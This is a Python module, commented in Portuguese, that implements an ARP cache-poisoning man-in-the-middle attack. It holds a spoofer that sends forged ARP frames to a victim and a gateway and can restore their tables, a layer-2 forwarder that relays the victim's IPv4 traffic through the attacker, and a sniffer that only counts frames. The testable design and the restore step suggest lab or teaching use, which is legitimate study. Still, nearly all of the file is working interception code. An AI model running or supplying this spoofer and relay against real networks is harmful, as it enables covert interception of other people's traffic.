"""Spoofer ARP, forwarder e sniffer — todos sobre raw sockets.

As classes recebem o socket por injeção, o que permite testar toda a lógica
com um FakeSocket (sem root e sem rede). Em produção, main.py injeta os
sockets AF_PACKET reais.
"""

from __future__ import annotations

import socket
import threading
import time
from typing import Callable

import arp

CAPTURE_TIMEOUT = 0.5


class ArpSpoofer:
    """Envia ARP replies/requests forjados e depois restaura as tabelas."""

    def __init__(
        self,
        sock: socket.socket,
        attacker_mac: str,
        attacker_ip: str,
        victim_ip: str,
        victim_mac: str,
        gateway_ip: str,
        gateway_mac: str,
        interval: float = 2.0,
        restore_times: int = 5,
        sleep: Callable[[float], None] = time.sleep,
    ) -> None:
        self.sock = sock
        self.attacker_mac = attacker_mac
        self.attacker_ip = attacker_ip
        self.victim_ip = victim_ip
        self.victim_mac = victim_mac
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac
        self.interval = interval
        self.restore_times = restore_times
        self.sleep = sleep

    def poison_frames(self) -> list[bytes]:
        """4 frames: reply+request para a vítima e reply+request para o gateway."""
        return [
            # vítima: "o gateway é o atacante"
            arp.build_arp_frame(
                self.victim_mac, self.attacker_mac, 2,
                self.attacker_mac, self.gateway_ip,
                self.victim_mac, self.victim_ip,
            ),
            arp.build_arp_frame(
                self.victim_mac, self.attacker_mac, 1,
                self.attacker_mac, self.gateway_ip,
                arp.ZERO_MAC, self.victim_ip,
            ),
            # gateway: "a vítima é o atacante"
            arp.build_arp_frame(
                self.gateway_mac, self.attacker_mac, 2,
                self.attacker_mac, self.victim_ip,
                self.gateway_mac, self.gateway_ip,
            ),
            arp.build_arp_frame(
                self.gateway_mac, self.attacker_mac, 1,
                self.attacker_mac, self.victim_ip,
                arp.ZERO_MAC, self.gateway_ip,
            ),
        ]

    def send_poison(self) -> None:
        for frame in self.poison_frames():
            self.sock.send(frame)

    def run(self, stop_event: threading.Event) -> None:
        while not stop_event.is_set():
            self.send_poison()
            self.sleep(self.interval)

    def restore(self, times: int | None = None) -> None:
        """Reenvia as associações legítimas para desfazer o envenenamento."""
        for _ in range(self.restore_times if times is None else times):
            self.sock.send(
                arp.build_arp_frame(
                    self.victim_mac, self.gateway_mac, 2,
                    self.gateway_mac, self.gateway_ip,
                    self.victim_mac, self.victim_ip,
                )
            )
            self.sock.send(
                arp.build_arp_frame(
                    self.gateway_mac, self.victim_mac, 2,
                    self.victim_mac, self.victim_ip,
                    self.gateway_mac, self.gateway_ip,
                )
            )


class Forwarder:
    """Relay L2 entre vítima e gateway.

    O IP (e portanto o checksum IPv4) permanece intacto: só reescrevemos os
    MACs Ethernet. O roteamento é feito pela origem do frame, que é o que
    permite à vítima continuar acessando a internet através do atacante:

    * frame vindo da vítima  -> reenvia para o gateway  (saída p/ internet);
    * frame vindo do gateway -> reenvia para a vítima    (respostas de volta).

    Em ambos os casos a origem Ethernet passa a ser o MAC do atacante.
    """

    def __init__(
        self,
        sock: socket.socket,
        attacker_mac: str,
        victim_mac: str,
        gateway_mac: str,
    ) -> None:
        self.sock = sock
        self.attacker_mac = arp.mac_to_bytes(attacker_mac)
        self.victim_mac = arp.mac_to_bytes(victim_mac)
        self.gateway_mac = arp.mac_to_bytes(gateway_mac)

    def process(self, frame: bytes) -> bytes | None:
        if len(frame) < 14:
            return None
        try:
            ethertype = arp.parse_ethertype(frame)
        except ValueError:
            return None
        if ethertype != arp.ETH_P_IP:
            return None

        src_mac = frame[6:12]
        if src_mac == self.victim_mac:
            next_hop = self.gateway_mac
        elif src_mac == self.gateway_mac:
            next_hop = self.victim_mac
        else:
            # frames que nós mesmos reenviamos (src = atacante) ou tráfego de
            # terceiros que não faz parte deste MITM: ignorar para evitar loop.
            return None
        return next_hop + self.attacker_mac + frame[12:]


class Sniffer:
    """Conta frames por protocolo e bytes, sem ler payload."""

    def __init__(self) -> None:
        self.counts = {"arp": 0, "ipv4": 0, "ipv6": 0, "other": 0, "bytes": 0, "drops": 0}

    def process(self, frame: bytes) -> None:
        self.counts["bytes"] += len(frame)
        try:
            ethertype = arp.parse_ethertype(frame)
        except ValueError:
            self.counts["other"] += 1
            return

        if ethertype == arp.ETH_P_ARP:
            self.counts["arp"] += 1
        elif ethertype == arp.ETH_P_IP:
            self.counts["ipv4"] += 1
        elif ethertype == 0x86DD:
            self.counts["ipv6"] += 1
        else:
            self.counts["other"] += 1

    def summary(self) -> str:
        return (
            f"arp={self.counts['arp']} ipv4={self.counts['ipv4']} "
            f"ipv6={self.counts['ipv6']} outros={self.counts['other']} "
            f"bytes={self.counts['bytes']} descartados={self.counts['drops']}"
        )


def _recv_loop(sock: socket.socket, stop_event: threading.Event, callback: Callable[[bytes], None]) -> None:
    sock.settimeout(CAPTURE_TIMEOUT)
    while not stop_event.is_set():
        try:
            frame, _ = sock.recvfrom(65535)
        except socket.timeout:
            continue
        callback(frame)


def capture_loop(
    sock: socket.socket,
    forwarder: Forwarder,
    sniffer: Sniffer,
    stop_event: threading.Event,
) -> None:
    """Captura, contabiliza e encaminha em uma única thread/socket."""

    def handle(frame: bytes) -> None:
        # Não contabilizamos nem reprocessamos os frames que nós mesmos
        # reenviamos (a captura AF_PACKET também vê o tráfego de saída).
        if len(frame) >= 12 and frame[6:12] == forwarder.attacker_mac:
            return
        sniffer.process(frame)
        out = forwarder.process(frame)
        if out is not None:
            try:
                sock.send(out)
            except OSError:
                # Frame maior que a MTU (GRO/GSO agregou segmentos) ou outro
                # erro transitório de envio: descarta este frame e segue.
                # Nunca deixamos a thread de captura morrer por um frame.
                sniffer.counts["drops"] += 1

    _recv_loop(sock, stop_event, handle)
